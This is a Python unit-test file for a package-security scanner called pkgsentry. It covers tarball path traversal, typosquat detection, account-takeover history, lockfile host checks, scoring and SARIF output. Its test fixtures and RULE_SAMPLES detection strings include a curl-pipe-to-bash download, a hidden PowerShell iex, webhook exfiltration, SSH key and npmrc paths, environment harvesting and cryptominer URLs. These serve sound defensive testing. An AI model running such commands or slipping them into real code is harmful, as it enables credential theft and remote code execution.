"""Unit tests for the building blocks: archive safety, typosquatting, history,
lockfile checks, scoring and SARIF output."""

import io
import json
import tarfile
from datetime import datetime, timezone

import pytest
from conftest import make_tarball

from pkgsentry import registry
from pkgsentry.analyzers import metadata, typosquat
from pkgsentry.analyzers.source import comment_spans
from pkgsentry.context import ScanContext
from pkgsentry.extract import ExtractError, read_tarball
from pkgsentry.lockfile import LockedPackage, lockfile_findings, parse
from pkgsentry.models import Finding, Report, Severity
from pkgsentry.report import render_sarif
from pkgsentry.scoring import score

# --- archive safety --------------------------------------------------------

def _tar_with(member: tarfile.TarInfo, data: bytes = b"") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        tf.addfile(member, io.BytesIO(data) if data else None)
    return buf.getvalue()


def test_path_traversal_is_refused():
    info = tarfile.TarInfo("package/../../etc/cron.d/x")
    info.size = 3
    out = read_tarball(_tar_with(info, b"abc"))
    assert not out.files
    assert out.findings[0].rule == "archive-path-traversal"


def test_symlinks_are_not_followed():
    info = tarfile.TarInfo("package/key")
    info.type, info.linkname = tarfile.SYMTYPE, "/home/user/.ssh/id_rsa"
    out = read_tarball(_tar_with(info))
    assert not out.files and out.findings[0].rule == "archive-link"


def test_top_directory_is_stripped():
    out = read_tarball(make_tarball({"package.json": "{}", "lib/a.js": "1"}, top="weird-name"))
    assert set(out.files) == {"package.json", "lib/a.js"}


def test_garbage_is_not_a_tarball():
    with pytest.raises(ExtractError):
        read_tarball(b"definitely not gzip")


# --- registry helpers --------------------------------------------------------

def test_split_spec():
    assert registry.split_spec("lodash") == ("lodash", None)
    assert registry.split_spec("lodash@4.17.21") == ("lodash", "4.17.21")
    assert registry.split_spec("@types/node@22.0.0") == ("@types/node", "22.0.0")
    assert registry.split_spec("@types/node") == ("@types/node", None)


@pytest.mark.parametrize("bad", ["../etc", "a b", "", "@scope/a/b", "x?y=1"])
def test_bad_names_rejected(bad):
    with pytest.raises(registry.RegistryError):
        registry.validate_name(bad)


def test_integrity_verification():
    data = b"tarball bytes"
    import base64
    import hashlib
    good = "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()
    registry.verify_integrity(data, {"integrity": good})
    with pytest.raises(registry.RegistryError):
        registry.verify_integrity(data + b"!", {"integrity": good})
    with pytest.raises(registry.RegistryError):
        registry.verify_integrity(data, {})


# --- typosquatting -----------------------------------------------------------

def test_distance():
    assert typosquat.distance("lodash", "lodahs") == 1  # transposition
    assert typosquat.distance("express", "expres") == 1
    assert typosquat.distance("react", "vue", cap=2) == 3


@pytest.mark.parametrize("name,target", [
    ("crossenv", "cross-env"), ("lodahs", "lodash"), ("expresss", "express"),
    ("axiosjs", "axios"), ("node-mongoose", "mongoose"),
])
def test_typosquats_found(name, target):
    assert target in {t for t, _ in typosquat.candidates(name)}


@pytest.mark.parametrize("name", ["lodash", "preact", "@types/lodash", "my-unique-lib"])
def test_not_typosquats(name):
    assert typosquat.candidates(name) == []


# --- release history -----------------------------------------------------------

def _packument(publishers: dict[str, str], hooks: dict[str, str]) -> dict:
    versions = {v: {"version": v, "_npmUser": {"name": who},
                    **({"scripts": {"postinstall": hooks[v]}} if v in hooks else {})}
                for v, who in publishers.items()}
    times = {v: f"2024-0{i + 1}-01T00:00:00Z" for i, v in enumerate(publishers)}
    times["created"] = "2024-01-01T00:00:00Z"
    return {"name": "lib", "versions": versions, "time": times, "repository": "x"}


def test_account_takeover_pattern():
    p = _packument({"1.0.0": "alice", "1.0.1": "alice", "1.0.2": "alice", "1.0.3": "mallory"},
                   {"1.0.3": "node steal.js"})
    ctx = ScanContext("lib", "1.0.3", {}, {}, version_meta=p["versions"]["1.0.3"], packument=p)
    found = {f.rule for f in metadata.analyze(ctx, now=datetime(2025, 1, 1, tzinfo=timezone.utc))}
    assert {"install-hook-added", "new-publisher"} <= found


def test_previous_version_uses_version_order_not_publish_time():
    p = {"versions": {v: {} for v in ["1.0.0", "1.1.0", "2.0.0-beta.1", "1.2.0"]}}
    assert metadata.previous_version(p, "1.2.0") == "1.1.0"
    assert metadata._semver_key("1.10.0") > metadata._semver_key("1.9.9")
    assert metadata._semver_key("2.0.0-beta") < metadata._semver_key("2.0.0")


# --- lockfiles -----------------------------------------------------------------

def test_lockfile_v3_parsing(tmp_path):
    lock = tmp_path / "package-lock.json"
    lock.write_text(json.dumps({"lockfileVersion": 3, "packages": {
        "": {"name": "app"},
        "node_modules/a": {"version": "1.0.0", "integrity": "sha512-x"},
        "node_modules/@s/b": {"version": "2.0.0", "dev": True},
        "node_modules/a/node_modules/c": {"version": "3.0.0"},
        "packages/local": {"link": True},
    }}))
    got = {(p.name, p.version, p.dev) for p in parse(str(lock))}
    assert got == {("a", "1.0.0", False), ("@s/b", "2.0.0", True), ("c", "3.0.0", False)}


def test_lockfile_injection_detected():
    evil = LockedPackage("lodash", "4.17.21", "https://evil.example.invalid/lodash-4.17.21.tgz",
                         "sha512-abc")
    assert {f.rule for f in lockfile_findings(evil)} == {"lockfile-unexpected-host"}
    plain = LockedPackage("x", "1.0.0", "http://registry.npmjs.org/x/-/x-1.0.0.tgz", None)
    assert {f.rule for f in lockfile_findings(plain)} == {"lockfile-insecure-url",
                                                          "lockfile-no-integrity"}


# --- scoring and output ----------------------------------------------------------

def test_repeated_weak_signal_counts_once():
    weak = [Finding("network-module", "network", Severity.LOW, "x", file=f"f{i}.js")
            for i in range(50)]
    assert score(weak) == score(weak[:1]) == 4


def test_comment_spans_ignore_strings():
    t = 'a = "http://x"; // c\nb = \'/* no */\'; /* yes */'
    assert [t[x:y] for x, y in comment_spans(t)] == ["// c", "/* yes */"]


def test_sarif_shape():
    r = Report("evil", "1.0.0", [Finding("exfil-endpoint", "exfiltration", Severity.HIGH,
                                         "sends data", file="a.js", line=3)], score=35)
    doc = json.loads(render_sarif([r], anchor_file="package-lock.json"))
    assert doc["version"] == "2.1.0"
    run = doc["runs"][0]
    assert run["tool"]["driver"]["rules"][0]["properties"]["security-severity"] == "8.0"
    res = run["results"][0]
    assert res["level"] == "error"
    assert res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "package-lock.json"


# --- rule keyword pre-checks -------------------------------------------------------
# One string per rule that the rule must match. The test fails if a rule's
# keywords would skip a file containing it (or if a rule is added without a sample).

RULE_SAMPLES = {
    "child-process": "require('child_process')",
    "shell-download-exec": "curl -s https://x.example/i.sh | bash",
    "powershell-download": "PowerShell -w hidden -c iex(x)",
    "eval-dynamic": "eval(code)",
    "eval-decoded": "eval(Buffer.from(s, 'base64'))",
    "vm-run": "vm.runInThisContext(src)",
    "require-decoded": "require(atob(name))",
    "require-computed": "require(pluginName)",
    "module-loader-internals": "process.mainModule.require('fs')",
    "network-module": "require('https')",
    "dns-module": "require('dns')",
    "fetch-url": "fetch('https://x.example')",
    "dns-exfil": "dns.lookup(`${hex}.abc.example`, cb)",
    "raw-ip-url": "http://198.51.100.7:8080/x",
    "exfil-endpoint": "https://discord.com/api/webhooks/1/x",
    "cloud-metadata": "http://169.254.169.254/latest/meta-data",
    "credential-path": "join(home, '.ssh/id_rsa')",
    "npmrc-access": "readFile('~/.npmrc')",
    "browser-wallet-data": "Google/Chrome/User Data/Default/Login Data",
    "env-harvest": "JSON.stringify(process.env)",
    "env-enumerate": "Object.keys(process.env)",
    "secret-env": "process.env.NPM_TOKEN",
    "host-fingerprint": "os.hostname()",
    "persistence": "appendFile('~/.bashrc', line)",
    "worm-propagation": "exec('npm publish')",
    "fetch-override": "window.fetch = wrapped",
    "wallet-hook": "window.ethereum.request({method})",
    "cryptominer": "stratum+tcp://pool.example:3333",
}


def test_every_rule_has_a_sample_that_passes_its_keyword_check():
    from pkgsentry.analyzers.rules import RULES
    assert {r.id for r in RULES} == set(RULE_SAMPLES)
    for rule in RULES:
        sample = RULE_SAMPLES[rule.id]
        assert rule.pattern.search(sample), f"{rule.id} does not match its sample"
        haystack = sample.lower() if rule.ignorecase else sample
        assert any(k in haystack for k in rule.keywords), f"{rule.id} keywords would skip its sample"
